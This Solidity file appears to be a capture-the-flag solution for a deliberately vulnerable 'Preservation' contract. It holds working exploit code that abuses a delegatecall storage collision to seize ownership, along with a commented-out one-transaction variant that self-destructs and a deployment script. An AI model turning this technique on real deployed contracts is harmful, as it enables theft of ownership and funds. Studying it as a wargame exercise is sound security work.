// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Preservation} from "z_levels/Preservation.sol";

// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// interface IPreservation {
//     function setFirstTime(uint256) external;
//     function owner() external view returns (address);
// }

// /*
//  * This contract:
//  * 1. Becomes the library
//  * 2. Steals ownership
//  * 3. Selfdestructs
//  */
// contract OneTxEvil {
//     // match Preservation storage
//     address public slot0;
//     address public slot1;
//     address public owner;

//     constructor(IPreservation target, address player) {
//         // overwrite timeZone1Library
//         target.setFirstTime(uint256(uint160(address(this))));

//         // delegatecall now hits THIS setTime()
//         target.setFirstTime(uint256(uint160(player)));

//         // remove ourselves from chain
//         selfdestruct(payable(player));
//     }

//     function setTime(uint256 _player) public {
//         owner = address(uint160(_player));
//     }
// }

// contract PreservationOneTxScript is Script {
//     function run() external {
//         uint256 pk = vm.envUint("PRIVATE_KEY");
//         address player = vm.addr(pk);

//         IPreservation preservation =
//             IPreservation();

//         vm.startBroadcast(pk);

//         new OneTxEvil(preservation, player);

//         vm.stopBroadcast();

//         console.log("Owner after attack:", preservation.owner());
//     }
// }


contract PreservationHack{

    Preservation p;
    address public slot1;
    address public owner;

    constructor(address _target){
        p = Preservation(_target);
    }

    function attack() external {
        p.setFirstTime(uint256(uint160(address(this))));
        p.setFirstTime(uint256(uint160(msg.sender)));

    }

    function setTime(uint256 _player) public {
        owner = address(uint160(_player));
    }

    function getOwner() external view returns (address){
        return p.owner();
    }
}